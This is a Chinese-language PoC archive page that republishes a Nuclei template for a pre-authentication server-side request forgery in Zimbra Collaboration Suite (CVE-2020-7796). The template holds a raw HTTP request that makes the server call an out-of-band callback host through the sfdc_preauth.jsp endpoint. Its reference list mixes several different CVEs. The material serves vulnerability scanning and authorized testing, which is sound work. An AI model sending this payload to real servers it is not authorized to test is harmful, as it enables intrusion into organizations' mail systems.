---
title: 'zimbra-preauth-ssrf: Zimbra Collaboration Suite - Server-Side Request Forgery'
cve: ''
severity: 高危
type: ''
vendor: zimbra
product: Zimbra Collaboration Suite
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/zimbra-preauth-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/bxnfXRurp87tsEDifjGPg88JQPoTHw22YIdZw7w-wPE70n4Ap6fVRgzq1vPULqV-gDIAjjSE8VbTOJWtS8okqHLVXEXpy74n0e_kTrVsmwg5cF0q-_r1H4r0b-9aBqSM_g
references:
- https://www.armis.com/threat-alert/zimbra-collaboration-suite-ssrf-vulnerability/
- https://nvd.nist.gov/vuln/detail/CVE-2025-25065
- https://www.fortiguard.com/encyclopedia/ips/60381
- https://www.invicti.com/web-application-vulnerabilities/zimbra-collaboration-suite-ssrf-cve-2020-7796
- https://www.tenable.com/plugins/pipeline/issues/197426
- https://www.rapid7.com/db/vulnerabilities/zimbra-collaboration-cve-2021-35209/
- https://s4e.io/tools/zimbra-collaboration-suite-server-side-request-forgery
- https://cybersecuritynews.com/zimbra-ssrf-vulnerability/
- https://gbhackers.com/critical-zimbra-ssrf-flaw/
- https://cyble.com/blog/breaking-down-zimbras-latest-security-threats/
- https://wiki.zimbra.com/wiki/Security_Center
- https://blog.viettelcybersecurity.com/a-saga-of-code-executions-on-zimbra/
---

# zimbra-preauth-ssrf: Zimbra Collaboration Suite - Server-Side Request Forgery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bxnfXRurp87tsEDifjGPg88JQPoTHw22YIdZw7w-wPE70n4Ap6fVRgzq1vPULqV-gDIAjjSE8VbTOJWtS8okqHLVXEXpy74n0e_kTrVsmwg5cF0q-_r1H4r0b-9aBqSM_g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Zimbra Collaboration Suite
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Zimbra Collaboration Suite (ZCS) allows remote unauthenticated attackers to cause the product to include content returned by third-party servers and use it as its own code.

## PoC

```yaml
id: zimbra-preauth-ssrf

info:
  name: Zimbra Collaboration Suite - Server-Side Request Forgery
  author: gy741
  severity: critical
  description: Zimbra Collaboration Suite (ZCS) allows remote unauthenticated attackers to cause the product to include content returned by third-party servers and use it as its own code.
  reference:
    - https://www.adminxe.com/2183.html
    - https://nvd.nist.gov/vuln/detail/CVE-2020-7796
    - https://wiki.zimbra.com/wiki/Zimbra_Releases/8.8.15/P7
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 9.8
    cve-id: CVE-2020-7796
    cwe-id: CWE-99,CWE-918
  metadata:
    max-request: 1
  tags: zimbra,ssrf,oast,vuln

http:
  - raw:
      - |
        GET /service/error/sfdc_preauth.jsp?session=s&userid=1&server=http://{{interactsh-url}}%23.salesforce.com/ HTTP/1.1
        Host: {{Hostname}}
        Accept: */*

    matchers:
      - type: word
        part: interactsh_protocol # Confirms the HTTP Interaction
        words:
          - "http"
# digest: 4a0a00473045022036c5421ac4503bb98a8aae1e8e1f1d8542ab193a7bb4412592ae93aebf307f6e022100d5176941e662fd875137de161808b4502bfc36f5856bf3111099b1f2025eb0ba:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_zimbra-preauth-ssrf-zimbra-collaboration-suite-server-side-request-forgery.yaml`](../../pocs/2025/2025_zimbra-preauth-ssrf-zimbra-collaboration-suite-server-side-request-forgery.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/zimbra-preauth-ssrf.yaml
- https://www.armis.com/threat-alert/zimbra-collaboration-suite-ssrf-vulnerability/
- https://nvd.nist.gov/vuln/detail/CVE-2025-25065
- https://www.fortiguard.com/encyclopedia/ips/60381
- https://www.invicti.com/web-application-vulnerabilities/zimbra-collaboration-suite-ssrf-cve-2020-7796
- https://www.tenable.com/plugins/pipeline/issues/197426
- https://www.rapid7.com/db/vulnerabilities/zimbra-collaboration-cve-2021-35209/
- https://s4e.io/tools/zimbra-collaboration-suite-server-side-request-forgery
- https://cybersecuritynews.com/zimbra-ssrf-vulnerability/
- https://gbhackers.com/critical-zimbra-ssrf-flaw/
- https://cyble.com/blog/breaking-down-zimbras-latest-security-threats/
- https://wiki.zimbra.com/wiki/Security_Center
- https://blog.viettelcybersecurity.com/a-saga-of-code-executions-on-zimbra/
